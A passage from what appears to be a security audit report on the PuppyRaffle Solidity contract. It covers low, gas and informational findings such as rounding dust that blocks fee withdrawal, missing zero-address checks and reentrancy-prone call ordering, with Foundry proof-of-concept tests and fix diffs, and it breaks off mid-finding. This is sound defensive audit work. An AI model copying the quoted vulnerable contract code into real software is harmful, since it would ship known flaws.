6. The existing test `testGetActivePlayerIndexManyPlayers` already shows that `playerOne` maps to `0` and `playerTwo` to `1`; the bug appears when comparing **any non-player** to **`playerOne`**, both yielding `0`.

**Proof of Code:**

<details>

<Summary>Foundry test reproducing ambiguous return value</Summary>

```javascript
function testGetActivePlayerIndexReturnsZeroForMissingAndForIndexZero() public {
    address[] memory players = new address[](1);
    players[0] = playerOne;
    puppyRaffle.enterRaffle{value: entranceFee}(players);

    assertEq(puppyRaffle.getActivePlayerIndex(playerOne), 0);

    address stranger = makeAddr("stranger");
    assertEq(puppyRaffle.getActivePlayerIndex(stranger), 0);
}
```

Run: `forge test --match-test testGetActivePlayerIndexReturnsZeroForMissingAndForIndexZero -vvv`

</details>

**Recommended Mitigation:**

**Option A (preferred):** Return whether the player was found and the index:

```solidity
function getActivePlayerIndex(address player) external view returns (bool found, uint256 index) {
    for (uint256 i = 0; i < players.length; i++) {
        if (players[i] == player) {
            return (true, i);
        }
    }
    return (false, 0);
}
```

**Option B:** Revert when the player is not found (index `0` only means “first player”):

```solidity
function getActivePlayerIndex(address player) external view returns (uint256) {
    for (uint256 i = 0; i < players.length; i++) {
        if (players[i] == player) {
            return i;
        }
    }
    revert("PuppyRaffle: Player not found");
}
```

**Option C:** Maintain `mapping(address => uint256) playerIndex` (use `index + 1` in storage if you need `0` to mean “not registered”).

Update NatSpec and any off-chain consumers when changing the return shape.

#### Likelihood & Impact:
**IMPACT:** LOW  
**LIKELIHOOD:** LOW
**SEVERITY:** LOW

### [L-2] Mishandling of ETH — rounding dust and strict `PuppyRaffle::withdrawFees` balance check

**Description:** `PuppyRaffle` splits collected entry fees in `PuppyRaffle::selectWinner` using **two independent** integer divisions. Solidity truncates toward zero, so the sum of the parts can be **less than** `PuppyRaffle::totalAmountCollected`. The leftover wei (“dust”) stays on the contract but is **not** credited to `PuppyRaffle::totalFees` or sent to the winner.

```javascript
uint256 totalAmountCollected = players.length * entranceFee;
uint256 prizePool = (totalAmountCollected * 80) / 100;
uint256 fee = (totalAmountCollected * 20) / 100;
// dust = totalAmountCollected - prizePool - fee  (can be > 0)
```

Later, `PuppyRaffle::withdrawFees` assumes **all** contract ETH is exactly accounted for by `PuppyRaffle::totalFees`:

```javascript
require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
```

If **any** dust exists on the balance (from rounding, forced ETH via `selfdestruct`, or a prior failed/partial accounting edge case), this `require` **fails** even when `PuppyRaffle::players.length == 0` and fees should be withdrawable. The `PuppyRaffle::feeAddress` cannot pull fees until the balance matches `PuppyRaffle::totalFees` exactly — dust is **not withdrawable** through the intended path.

**Note:** With the default `PuppyRaffle::entranceFee = 1 ether` (`1e18` wei), `1e18` is divisible by `100`, so `PuppyRaffle::players.length * PuppyRaffle::entranceFee` is also divisible by `100` and **dust is 0** in the happy path. The issue remains a **design flaw** for other fee values and for accounting invariants.

<details>

<Summary>Where ETH moves in a completed round</Summary>

```
enterRaffle  ->  contract balance += entranceFee per player
selectWinner ->  winner.call(prizePool)     (80%, floored)
              ->  totalFees += fee         (20%, floored)
              ->  dust stays on contract  (if any)
withdrawFees ->  only if balance == totalFees (exact)
```

</details>

**Impact:**

- **Stranded wei:** Up to **99 wei per raffle round** when `PuppyRaffle::totalAmountCollected % 100 != 0` (with 80/20 split); permanently unassigned by protocol logic.
- **Blocked fee withdrawal:** If `PuppyRaffle::address(this).balance > PuppyRaffle::totalFees` (dust or extra ETH), `PuppyRaffle::withdrawFees` reverts — **fee collection DoS** until balance equals `PuppyRaffle::totalFees` exactly (often impossible without a manual sweep not present in the contract).
- **Broken accounting invariant:** Internal ledger (`PuppyRaffle::totalFees`) does not match economic reality (contract balance minus prize already sent).
- **Low user-facing loss** per incident, but violates expected fund flow for `PuppyRaffle::feeAddress` and accumulates over many rounds if fees are “odd” wei amounts.

**Proof of Concept:**

1. Deploy `PuppyRaffle` with a `PuppyRaffle::entranceFee` **not** divisible by `100` (e.g. `3 wei` per ticket for illustration, or any value where `PuppyRaffle::entranceFee * PuppyRaffle::players.length % 100 != 0`).
2. Four players enter: `PuppyRaffle::totalAmountCollected = 12 wei` (example: `4 × 3 wei`).
3. Compute off-chain:
   - `PuppyRaffle::prizePool = 12 * 80 / 100 = 9`
   - `PuppyRaffle::fee = 12 * 20 / 100 = 2`
   - `PuppyRaffle::dust = 12 - 9 - 2 = 1 wei`
4. After `PuppyRaffle::selectWinner`, winner receives **9 wei**, `PuppyRaffle::totalFees` increases by **2**, **1 wei** remains on the contract.
5. When no active players remain, call `withdrawFees`:
   - `PuppyRaffle::address(this).balance` is at least **1** (dust) plus any other residual
   - `PuppyRaffle::totalFees` is **2**
   - `PuppyRaffle::balance == PuppyRaffle::totalFees` is **false** → transaction **reverts** with `"There are currently players active!"` (misleading message).
6. The **1 wei dust** (and any similar remainder) cannot be collected by `PuppyRaffle::feeAddress` or winner through existing functions.

**Recommended Mitigation:**

**1. Fix the split math (primary — in `selectWinner`):**

```diff
-       uint256 prizePool = (totalAmountCollected * 80) / 100;
-       uint256 fee = (totalAmountCollected * 20) / 100;
+       uint256 prizePool = (totalAmountCollected * 80) / 100;
+       uint256 fee = totalAmountCollected - prizePool; // absorbs rounding dust into fee
```

Alternatively compute `fee` first and set `prizePool = totalAmountCollected - fee`. Either way enforce **`prizePool + fee == totalAmountCollected`**.

**2. Relax `withdrawFees` (secondary — fee withdrawal path):**

```diff
    function withdrawFees() external {
-       require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
+       require(players.length == 0, "PuppyRaffle: There are currently players active!");
+       require(address(this).balance >= uint256(totalFees), "PuppyRaffle: Insufficient balance for fees");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
```

Optional: `recoverDust()` to `feeAddress` / owner for `balance - totalFees - reservedPrizes` if using pull payments ([M-2]).

**3. Constructor guard (optional):**

```solidity
require(_entranceFee % 100 == 0, "PuppyRaffle: entranceFee must be divisible by 100");
```

Documents that 80/20 split is exact for the deployed fee.

#### Likelihood & Impact:
**IMPACT:** LOW  
**LIKELIHOOD:** HIGH
**SEVERITY:** LOW

# Gas

### [G-1] Unchanged state variables should be declared as `constant` or `immutable`

**Description:** Several values in `PuppyRaffle` are written once (in the constructor or never at all) and never updated again, but they are stored as regular state variables. That costs extra gas on deployment and on reads/writes compared to `constant` / `immutable`.

Examples:

- `raffleDuration` — set in the constructor, never modified (only `raffleStartTime` changes each round).
- `commonImageUri`, `rareImageUri`, `legendaryImageUri` — private strings only used to populate mappings in the constructor; the URI strings themselves never change.
- Fee split literals in `selectWinner()` — `80`, `20`, and `100` are magic numbers repeated every draw; they should be named constants.

`entranceFee` is already `immutable` (good). `COMMON_RARITY`, `RARE_RARITY`, and name strings are already `constant` (good).

<details>

<Summary>Relevant state declarations</Summary>

```solidity
uint256 public raffleDuration;  // never updated after constructor

string private commonImageUri = "ipfs://...";
string private rareImageUri = "ipfs://...";
string private legendaryImageUri = "ipfs://...";

// In selectWinner():
uint256 prizePool = (totalAmountCollected * 80) / 100;
uint256 fee = (totalAmountCollected * 20) / 100;
```

</details>

**Impact:** Higher deployment and runtime gas than necessary. Immutable/constant values are embedded in bytecode (cheaper reads) instead of occupying storage slots (SLOAD/SSTORE). No direct security breach, but avoidable cost for users and the protocol.

**Proof of Concept:** Run `forge build` and inspect storage layout, or compare gas of `selectWinner` before/after marking `raffleDuration` as `immutable`. Slither/Aderyn also flag “should be constant/immutable” style issues on such variables.

**Recommended Mitigation:**

```diff
+   uint256 public constant PRIZE_POOL_PERCENTAGE = 80;
+   uint256 public constant FEE_PERCENTAGE = 20;
+   uint256 public constant PERCENTAGE_PRECISION = 100;

-   uint256 public raffleDuration;
+   uint256 public immutable raffleDuration;

-   string private commonImageUri = "ipfs://...";
+   string private constant COMMON_IMAGE_URI = "ipfs://...";
   // same for rare / legendary URIs
```

Optionally, use the constant URI strings directly in `tokenURI()` and drop `rarityToUri` / `rarityToName` storage writes in the constructor if metadata is fixed — larger gas savings, slightly larger refactor.

#### Likelihood & Impact:
**IMPACT:** LOW
**LIKELIHOOD:** HIGH
**SEVERITY:** GAS

### [G-2] Storage variables in loops are not cached in memory

**Description:** Several loops read from **storage** on every iteration (especially `players.length` and entries in `players`). In Solidity, each storage read costs gas (warm/cold SLOAD). Values that do not change during the loop should be copied to a **stack/memory** variable once before the loop.

Main examples in `PuppyRaffle`:

1. **`enterRaffle` — duplicate check (nested loops)** — `players.length` is read from storage in both loop conditions on every iteration. The inner loop also repeatedly reads `players[i]` from storage.

2. **`getActivePlayerIndex`** — `for (uint256 i = 0; i < players.length; i++)` re-reads `players.length` each time.

3. **`_isActivePlayer`** — same pattern as `getActivePlayerIndex`.

<details>

<Summary>Code in `enterRaffle`</Summary>

```solidity
for (uint256 i = 0; i < players.length - 1; i++) {
    for (uint256 j = i + 1; j < players.length; j++) {
        require(players[i] != players[j], "PuppyRaffle: Duplicate player");
    }
}
```

</details>

**Impact:** Unnecessary gas for callers, growing with `players.length`. Worst case is the O(n²) duplicate check: each extra SLOAD multiplies cost across both loops.

**Proof of Concept:** Compare gas of `enterRaffle` with 100 players before and after caching (Foundry gas report or `gasleft()` in a test). Each uncached `players.length` read is an additional SLOAD (~100 warm gas per read after EIP-2929, more when cold).

**Recommended Mitigation:** Cache length and reuse loaded addresses:

```diff
    function enterRaffle(address[] memory newPlayers) public payable {
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
+       uint256 newPlayersLength = newPlayers.length;
-       for (uint256 i = 0; i < newPlayers.length; i++) {
+       for (uint256 i = 0; i < newPlayersLength; i++) {
            players.push(newPlayers[i]);
        }
+       uint256 playersLength = players.length;
-       for (uint256 i = 0; i < players.length - 1; i++) {
-           for (uint256 j = i + 1; j < players.length; j++) {
-               require(players[i] != players[j], "PuppyRaffle: Duplicate player");
+       for (uint256 i = 0; i < playersLength - 1; i++) {
+           address playerI = players[i];
+           for (uint256 j = i + 1; j < playersLength; j++) {
+               require(playerI != players[j], "PuppyRaffle: Duplicate player");
            }
        }
    }

    function getActivePlayerIndex(address player) external view returns (uint256) {
+       uint256 playersLength = players.length;
-       for (uint256 i = 0; i < players.length; i++) {
+       for (uint256 i = 0; i < playersLength; i++) {
            if (players[i] == player) {
                return i;
            }
        }
        return 0;
    }
```

#### Likelihood & Impact:
**IMPACT:** LOW  
**LIKELIHOOD:** HIGH
**SEVERITY:** GAS

# Informational

### [I-1] Floating pragma (`^0.7.6`)

**Description:** The contract uses a floating pragma (`^0.7.6`), allowing any compatible 0.7.x compiler. That can produce **different bytecode** across builds.

**Impact:** Harder to verify reproducible deployments and match audited bytecode to on-chain code.

**Proof of Concept:** `pragma solidity ^0.7.6;` in `PuppyRaffle.sol`.

**Recommended Mitigation:** Use an exact version: `pragma solidity 0.7.6;` and lock `solc_version` in `foundry.toml`.

#### Likelihood & Impact:
**IMPACT:** INFORMATIONAL
**LIKELIHOOD:** HIGH
**SEVERITY:** INFORMATIONAL

### [I-2] Using outdated version of Solidity is not recommended.

**Description:** `PuppyRaffle` is compiled with Solidity **0.7.6** (`pragma solidity ^0.7.6`). Version 0.7.x is legacy; current production contracts typically use **0.8.x** (built-in overflow checks, custom errors, improved tooling support from Slither/Aderyn/Foundry).
Note: README lists **Solc 0.7.6** as a compatibility requirement — this finding is a maintenance / best-practice recommendation, not a vulnerability in the deployed configuration.
**Impact:**
- Arithmetic overflow/underflow requires manual `SafeMath` discipline (errors are easier in 0.8+).
- Weaker alignment with modern OpenZeppelin releases and audit tooling defaults.
- Long-term integration risk if dependencies move to 0.8-only.
**Proof of Concept:**

```javascript
pragma solidity ^0.7.6;
```

#### Likelihood & Impact:
**IMPACT:** INFORMATIONAL
**LIKELIHOOD:** HIGH
**SEVERITY:** INFORMATIONAL

**Recommended Mitigation:** Please use a newer version like `0.8.18`

### [I-3] Missing checks for `address(0)` when assigning address state variables

**Description:** `PuppyRaffle` assigns several `address` values without validating they are non-zero. The zero address cannot receive ETH reliably (transfers fail or funds are effectively lost) and should not be used as a fee recipient or active player.

Affected paths:

1. **Constructor** — `feeAddress = _feeAddress` with no `require(_feeAddress != address(0))`.
2. **`changeFeeAddress`** — `feeAddress = newFeeAddress` with no zero check (owner can set fees to the zero address).
3. **`enterRaffle`** — `players.push(newPlayers[i])` allows `address(0)` in the raffle. A refunded slot is also set to `address(0)`, so zero is a valid “empty” marker; letting users **enter** as `address(0)` pollutes the player list.

<details>

<Summary>Code locations</Summary>

```solidity
constructor(..., address _feeAddress, ...) {
    feeAddress = _feeAddress;  // no zero check
}

function changeFeeAddress(address newFeeAddress) external onlyOwner {
    feeAddress = newFeeAddress;  // no zero check
}

function enterRaffle(address[] memory newPlayers) public payable {
    for (...) {
        players.push(newPlayers[i]);  // address(0) allowed
    }
}
```

</details>

**Impact:** The contract `PuppyRaffle` can be broken without `address(0)` check

- **Fee accounting:** If `feeAddress` is `address(0)`, `withdrawFees()` may revert on `call` or send fees to an uncontrolled address, locking or destroying accumulated fees.
- **Raffle integrity:** If `address(0)` is an active “player,” `selectWinner()` can pick index `0` as winner; `winner.call{value: prizePool}` can fail or send the prize pool to the zero address, breaking the raffle and risking loss of funds.
- **Operational risk:** Owner mistake or malicious `changeFeeAddress(address(0))` disables fee collection without a clear on-chain error at assignment time.

**Proof of Concept:**

```solidity
// Deploy with zero fee address
new PuppyRaffle(entranceFee, address(0), duration);

// Or after deploy (as owner)
puppyRaffle.changeFeeAddress(address(0));

// Enter raffle with zero address
address[] memory p = new address[](1);
p[0] = address(0);
puppyRaffle.enterRaffle{value: entranceFee}(p);
```

**Recommended Mitigation:**

```diff
    constructor(..., address _feeAddress, ...) {
+       require(_feeAddress != address(0), "PuppyRaffle: Fee address cannot be zero");
        feeAddress = _feeAddress;
    }

    function changeFeeAddress(address newFeeAddress) external onlyOwner {
+       require(newFeeAddress != address(0), "PuppyRaffle: Fee address cannot be zero");
        feeAddress = newFeeAddress;
    }

    function enterRaffle(address[] memory newPlayers) public payable {
        for (uint256 i = 0; i < newPlayers.length; i++) {
+           require(newPlayers[i] != address(0), "PuppyRaffle: Invalid player");
            players.push(newPlayers[i]);
        }
    }
```

Empty `newPlayers` batches are covered in [I-7].

#### Likelihood & Impact:
**IMPACT:** INFORMATIONAL
**LIKELIHOOD:** MEDIUM
**SEVERITY:** INFORMATIONAL

### [I-4] `PuppyRaffle::selectWinner` does not follow CEI principle, that is not a best practice

**Description:** `selectWinner` mixes **state updates** and **external interactions** in an order that does not fully follow Checks-Effects-Interactions (CEI). After the checks, the function:

1. Writes to storage (`totalFees`, `tokenIdToRarity`).
2. Clears raffle state (`delete players`, updates `raffleStartTime`, `previousWinner`).
3. Sends ETH with `winner.call{value: prizePool}("")` (**external interaction**).
4. Mints with `_safeMint(winner, tokenId)` (**another external interaction** — may call `onERC721Received` on the winner).

```javascript
        delete players;
        raffleStartTime = block.timestamp;
        previousWinner = winner;
        (bool success,) = winner.call{value: prizePool}("");
        require(success, "PuppyRaffle: Failed to send prize pool to winner");
        _safeMint(winner, tokenId);
```

This is weaker than the [H-1] `refund` bug (state is mostly cleared before ETH is sent), but it is still not best practice:

- A **contract winner** can execute code in `receive` / `onERC721Received` while the raffle is in a **transitional** state (players deleted, prize sent, NFT not minted yet).
- Two separate external calls double the reentrancy surface compared to a single interaction at the end.
- Future changes to the function are more likely to introduce a critical reentrancy bug if CEI is not enforced consistently.

**Impact:**

- **Informational / defense-in-depth:** No demonstrated fund drain on its own in the current code path, unlike [H-1].
- **Integration risk:** Malicious or buggy winner contracts can reenter `PuppyRaffle` during `selectWinner` and interact with functions that were not designed for mid-draw state.
- **Maintainability:** Violates a standard audit pattern; reviewers and tools will continue to flag the function until CEI or `nonReentrant` is applied.

**Proof of Concept:**

1. Four players enter and time passes so `selectWinner` is allowed (`playersEntered` + `vm.warp`).
2. Suppose the winning slot is a **contract** with a `receive` or `onERC721Received` hook that calls back into `PuppyRaffle` (for example `enterRaffle` or `withdrawFees`).
3. `selectWinner` runs: `delete players` executes, then `winner.call` sends ETH and triggers the hook **before** `_safeMint` completes.
4. The callback observes `players.length == 0`, `previousWinner` already set, and NFT not yet minted — inconsistent mid-flight state for any new logic added later.
5. Compare with strict CEI: **all** storage updates and events finish first, then **one guarded block** for external calls (or use pull payments).

**Recommended Mitigation:**

The current `selectWinner` already does **most** storage updates before `winner.call`, but CEI is still incomplete because there are **two** external steps (`call` then `_safeMint`), so the winner can run code **between** prize payout and NFT mint. Mitigation: (1) finish **all** effects in one block, (2) run **all** external calls after, ideally behind `nonReentrant`, or (3) use pull payments so `selectWinner` has no ETH transfer.

Current order (simplified):

```
CHECKS  → requires
EFFECTS → totalFees, tokenIdToRarity, delete players, raffleStartTime, previousWinner
INTERACTION 1 → winner.call{value: prizePool}   ← winner can reenter here
INTERACTION 2 → _safeMint(winner, tokenId)      ← onERC721Received can reenter here
```

Recommended `selectWinner` (CEI layout):

```solidity
function selectWinner() external nonReentrant {
    // ============ CHECKS ============
    require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
    require(players.length >= 4, "PuppyRaffle: Need at least 4 players");

    // Read storage once (cache length before delete)
    uint256 playersLength = players.length;
    uint256 winnerIndex =
        uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % playersLength;
    address winner = players[winnerIndex];
    require(winner != address(0), "PuppyRaffle: Invalid winner");

    uint256 totalAmountCollected = playersLength * entranceFee;
    uint256 prizePool = (totalAmountCollected * 80) / 100;
    uint256 fee = (totalAmountCollected * 20) / 100;

    uint256 tokenId = totalSupply();
    uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;

    // ============ EFFECTS (all storage; no external calls) ============
    totalFees = totalFees + uint64(fee);

    if (rarity <= COMMON_RARITY) {
        tokenIdToRarity[tokenId] = COMMON_RARITY;
    } else if (rarity <= COMMON_RARITY + RARE_RARITY) {
        tokenIdToRarity[tokenId] = RARE_RARITY;
    } else {
        tokenIdToRarity[tokenId] = LEGENDARY_RARITY;
    }

    delete players;
    raffleStartTime = block.timestamp;
    previousWinner = winner;

    // event RaffleWinnerSelected(winner, tokenId);  // optional: emit before interactions

    // ============ INTERACTIONS (last; no storage writes after this) ============
    (bool success,) = winner.call{value: prizePool}("");
    require(success, "PuppyRaffle: Failed to send prize pool to winner");

    _safeMint(winner, tokenId);
}
```

#### Likelihood & Impact:
**IMPACT:** INFORMATIONAL
**LIKELIHOOD:** HIGH
**SEVERITY:** INFORMATIONAL

### [I-5] Magic numbers reduce readability and maintainability of `PuppyRaffle` smart contract

**Description:** Several important protocol parameters are written as **numeric literals** in function bodies instead of named `constant` variables. That makes the code harder to read, audit, and change safely.

Examples in `selectWinner`:

```javascript
uint256 prizePool = (totalAmountCollected * 80) / 100;
uint256 fee = (totalAmountCollected * 20) / 100;
// ...
uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;
```

Other literals:

- `require(players.length >= 4, ...)` — minimum players to draw a winner.
- Rarity thresholds already use `COMMON_RARITY` (70), `RARE_RARITY` (25), and `LEGENDARY_RARITY` (5), but the modulo base `100` is still a magic number.

The contract even contains **commented-out** constant names for the fee split, which suggests the intent was to name them but it was not finished:

```javascript
// uint256 public constant PRIZE_POOL_PERCENTAGE = 80;
// uint256 public constant FEE_PERCENTAGE = 20;
// uint256 public constant POOL_PRECISION = 100;
```

**Impact:**

- **Readability:** Reviewers must guess what `80` and `100` mean (prize share vs basis points).
- **Maintainability:** Changing the fee split requires hunting literals; risk of inconsistent updates (e.g. updating `prizePool` but not `fee`).
- **Audit / tooling noise:** Static analyzers and style guides (Slither, Aderyn, Solhint) flag magic numbers as informational issues.
- **No direct security bug** by itself, but increases the chance of arithmetic mistakes during future edits.

**Proof of Concept:**

1. Open `PuppyRaffle.sol` and search for `80`, `20`, and `100` in `selectWinner`.
2. Confirm there is no single named constant describing “80% to winner, 20% to fees, denominator 100”.
3. Run `slither .` or `aderyn` — magic-number / readability detectors may report these literals (depending on configuration).

**Recommended Mitigation:** Declare protocol constants and use them in calculations.

```diff
+   uint256 public constant PRIZE_POOL_PERCENTAGE = 80;
+   uint256 public constant FEE_PERCENTAGE = 20;
+   uint256 public constant PERCENTAGE_PRECISION = 100;
+   uint256 public constant MIN_PLAYERS = 4;
+   uint256 public constant RARITY_MODULO = 100;

    function selectWinner() external {
-       require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
+       require(players.length >= MIN_PLAYERS, "PuppyRaffle: Need at least 4 players");

-       uint256 prizePool = (totalAmountCollected * 80) / 100;
-       uint256 fee = (totalAmountCollected * 20) / 100;
+       uint256 prizePool = (totalAmountCollected * PRIZE_POOL_PERCENTAGE) / PERCENTAGE_PRECISION;
+       uint256 fee = (totalAmountCollected * FEE_PERCENTAGE) / PERCENTAGE_PRECISION;

-       uint256 rarity = uint256(keccak256(...)) % 100;
+       uint256 rarity = uint256(keccak256(...)) % RARITY_MODULO;
    }
```

Optionally add `require(PERCENTAGE_PRECISION == 100)` or `PRIZE_POOL_PERCENTAGE + FEE_PERCENTAGE == PERCENTAGE_PRECISION` in the constructor to document the split.

#### Likelihood & Impact:
**IMPACT:** INFORMATIONAL
**LIKELIHOOD:** HIGH
**SEVERITY:** INFORMATIONAL

### [I-6] Important state changes are missing or poorly specified events

**Description:** `PuppyRaffle` only defines three custom events, and several critical state transitions emit **nothing**. Off-chain services (indexers, frontends, monitoring) must replay every transaction to reconstruct raffle history.

**Currently defined:**

```javascript
event RaffleEnter(address[] newPlayers);
event RaffleRefunded(address player);
event FeeAddressChanged(address newFeeAddress);
```

**Coverage by function:**

| Function | State change | Event today |
|----------|--------------|-------------|
| `enterRaffle` | pushes players, takes ETH | `RaffleEnter` |
| `refund` | clears slot, returns ETH | `RaffleRefunded` |
| `selectWinner` | winner, prize, fee, mint, `delete players`, new `raffleStartTime` | **none** |
| `withdrawFees` | sends fees to `feeAddress`, resets `totalFees` | **none** |
| `changeFeeAddress` | updates `feeAddress` | `FeeAddressChanged` |
| `_safeMint` | NFT to winner | ERC721 `Transfer` only (from OpenZeppelin) |

**Gaps in existing events:**

1. **`PuppyRaffle::RaffleEnter(address[] newPlayers)`** — dynamic array in logs is gas-heavy and awkward to filter per player; no `msg.value` / post-entry `PuppyRaffle::players.length`; empty array possible if not blocked by `require`.

2. **`PuppyRaffle::RaffleRefunded(address player)`** — missing `PuppyRaffle::playerIndex` (important because `PuppyRaffle::players` has holes after refund); missing `amount` (`PuppyRaffle::entranceFee`); emitted **after** `sendValue` ([H-1]), so reentrancy can produce **duplicate** refund events in logs.

3. **`PuppyRaffle::FeeAddressChanged(address newFeeAddress)`** — no **previous** `PuppyRaffle::feeAddress`; no `indexed` topics for efficient filtering.

**Missing events (highest priority):**

- **`PuppyRaffle::selectWinner`** — no log for `PuppyRaffle::winner`, `PuppyRaffle::winnerIndex`, `PuppyRaffle::prizePool`, `PuppyRaffle::fee`, `PuppyRaffle::tokenId`, `PuppyRaffle::rarity`, or round reset. This is the core protocol outcome.
- **`PuppyRaffle::withdrawFees`** — no log that `PuppyRaffle::feeAddress` received `PuppyRaffle::totalFees`.

**Impact:**

- **Poor observability:** Users and integrators cannot reliably answer “who won?”, “what rarity?”, “how much fee was accrued/withdrawn?” from events alone.
- **Weaker monitoring / incident response:** Alerts on failed draws or fee movements require custom tx tracing instead of log subscriptions.
- **Indexer cost and fragility:** Subgraphs must decode internal storage changes or all function inputs/outputs manually.
- **No direct fund loss** — informational / operational risk, not a smart-contract exploit by itself.
- **Audit trail:** Discrepancy between [H-1] reentrancy and logs if `RaffleRefunded` fires multiple times before state is cleared.

**Proof of Concept:**

1. Deploy `PuppyRaffle` and run a full happy path: four players `PuppyRaffle::enterRaffle` → warp time → `PuppyRaffle::selectWinner` → later `PuppyRaffle::withdrawFees`.
2. Collect logs for the contract address (e.g. `forge test -vvvv`, or block explorer on testnet).
3. Observe:
   - `PuppyRaffle::RaffleEnter` on entry;
   - **no** custom event on `PuppyRaffle::selectWinner` (only `Transfer` from ERC721 mint if mint succeeds);
   - **no** event on `PuppyRaffle::withdrawFees`;
   - `PuppyRaffle::FeeAddressChanged` only if owner calls `PuppyRaffle::changeFeeAddress`.
4. Try to reconstruct from events alone: winner address, prize amount, fee accrued in that round, and `PuppyRaffle::tokenId` — **not available** without parsing transaction internal traces or reading storage via RPC `eth_call` at past blocks.
5. Call `PuppyRaffle::refund` and note `PuppyRaffle::RaffleRefunded` lacks `PuppyRaffle::playerIndex` — two different players cannot be distinguished in analytics when both map to “refunded” without tx input decoding.

**Recommended Mitigation:**

**1. Add events for missing flows:**

```diff
+   event RaffleWinnerSelected(
+       address indexed winner,
+       uint256 indexed tokenId,
+       uint256 winnerIndex,
+       uint256 prizePool,
+       uint256 fee,
+       uint256 rarity
+   );
+   event FeesWithdrawn(address indexed to, uint256 amount);
+   event RaffleRoundStarted(uint256 indexed raffleStartTime);
```

Emit in `PuppyRaffle::selectWinner` **after** all storage updates (`delete players`, `raffleStartTime`, `previousWinner`, `tokenIdToRarity`), **before** `winner.call` and `_safeMint` (CEI):

```javascript
delete players;
raffleStartTime = block.timestamp;
previousWinner = winner;
emit RaffleWinnerSelected(winner, tokenId, winnerIndex, prizePool, fee, rarity);
emit RaffleRoundStarted(raffleStartTime);
// then winner.call and _safeMint
```

In `withdrawFees`:

```javascript
emit FeesWithdrawn(feeAddress, feesToWithdraw);
```

**2. Improve existing events:**

```diff
-   event RaffleEnter(address[] newPlayers);
+   event RaffleEnter(address indexed player, uint256 amountPaid);
// emit once per player in loop, or:
+   event RaffleEnterBatch(uint256 count, uint256 totalPaid);

-   event RaffleRefunded(address player);
+   event RaffleRefunded(address indexed player, uint256 indexed playerIndex, uint256 amount);

-   event FeeAddressChanged(address newFeeAddress);
+   event FeeAddressChanged(address indexed oldFeeAddress, address indexed newFeeAddress);
```

**3. `PuppyRaffle::refund` emit order (align with [H-1] fix):**

```javascript
players[playerIndex] = address(0);
emit RaffleRefunded(playerAddress, playerIndex, entranceFee);
payable(msg.sender).sendValue(entranceFee);
```

**4. Optional:** `RaffleInitialized(entranceFee, feeAddress, raffleDuration)` in `constructor` for deployment audit trail.

#### Likelihood & Impact:
**IMPACT:** INFORMATIONAL
**LIKELIHOOD:** HIGH
**SEVERITY:** INFORMATIONAL

### [I-7] Missing `require` check in `PuppyRaffle::enterRaffle` for zero length array of `newPlayers`

**Description:** `PuppyRaffle::enterRaffle` accepts `newPlayers` with **`length == 0`**. The only payment check is:

```javascript
require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
```

When `newPlayers.length == 0`, the right-hand side is **0**, so the call passes with **`msg.value == 0`** and no `require` rejects the empty batch. The function still runs the duplicate-check loops and emits `RaffleEnter(newPlayers)` with an **empty array**.

There is no guard such as `require(newPlayers.length > 0, ...)`.

<details>

<Summary>Relevant code</Summary>

```javascript
function enterRaffle(address[] memory newPlayers) public payable {
    require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
    for (uint256 i = 0; i < newPlayers.length; i++) {
        players.push(newPlayers[i]);
    }
    for (uint256 i = 0; i < players.length - 1; i++) {
        for (uint256 j = i + 1; j < players.length; j++) {
            require(players[i] != players[j], "PuppyRaffle: Duplicate player");
        }
    }
    emit RaffleEnter(newPlayers);
}
```

</details>

**Impact:**

- **No entrants added**, but the transaction is not rejected with a clear error — breaks the expected invariant that `enterRaffle` always registers at least one player.

- **Fresh raffle (`players.length == 0`):** The duplicate loop evaluates `i < players.length - 1`. With length `0`, Solidity **0.7.6** **underflows** `players.length - 1`; the loop bound becomes enormous and the tx typically **runs out of gas** (self-DoS for the caller, not theft of protocol funds).

- **Active raffle (`players.length > 0`):** The call **succeeds** as a no-op: no new players, gas spent on duplicate checks, and **`RaffleEnter([])`** is emitted — misleading for indexers and monitoring ([I-6]).

- **No direct fund loss** for other users; severity is **informational / low** input-validation hygiene.

**Proof of Concept:**

**1 — Empty `newPlayers` on a fresh contract (OOG)**

```javascript
address[] memory empty = new address[](0);
puppyRaffle.enterRaffle{value: 0}(empty);
// players.length == 0 → duplicate loop underflow → OOG revert
```

**2 — Empty `newPlayers` while raffle already has players (no-op + event)**

```javascript
// After normal enterRaffle with >= 1 player
address[] memory empty = new address[](0);
puppyRaffle.enterRaffle{value: 0}(empty);
// succeeds; emits RaffleEnter([]); players unchanged
```

**Recommended Mitigation:**

Reject zero-length batches **before** any loops or `emit`:

```diff
    function enterRaffle(address[] memory newPlayers) public payable {
+       require(newPlayers.length > 0, "PuppyRaffle: Must enter at least one player");
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
```

This also prevents the `players.length - 1` underflow path when the global `players` array is still empty.

#### Likelihood & Impact:
**IMPACT:** INFORMATIONAL
**LIKELIHOOD:** LOW
**SEVERITY:** INFORMATIONAL

### [I-8] Duplicate check in `PuppyRaffle::enterRaffle` runs after `players.push` (checks should precede state changes)

**Description:** In `PuppyRaffle::enterRaffle`, payment is validated first, then every address in `newPlayers` is written to storage with `players.push`, and only **after that** the contract runs nested loops to reject duplicate addresses in `players`.

This violates the usual **checks-before-effects** ordering: validation that should fail the transaction is performed **after** state mutation.

<details>

<Summary>Current order in `enterRaffle`</Summary>

```javascript
function enterRaffle(address[] memory newPlayers) public payable {
    require(msg.value == entranceFee * newPlayers.length, "...");

    // Effects first
    for (uint256 i = 0; i < newPlayers.length; i++) {
        players.push(newPlayers[i]);
    }

    // Checks second
    for (uint256 i = 0; i < players.length - 1; i++) {
        for (uint256 j = i + 1; j < players.length; j++) {
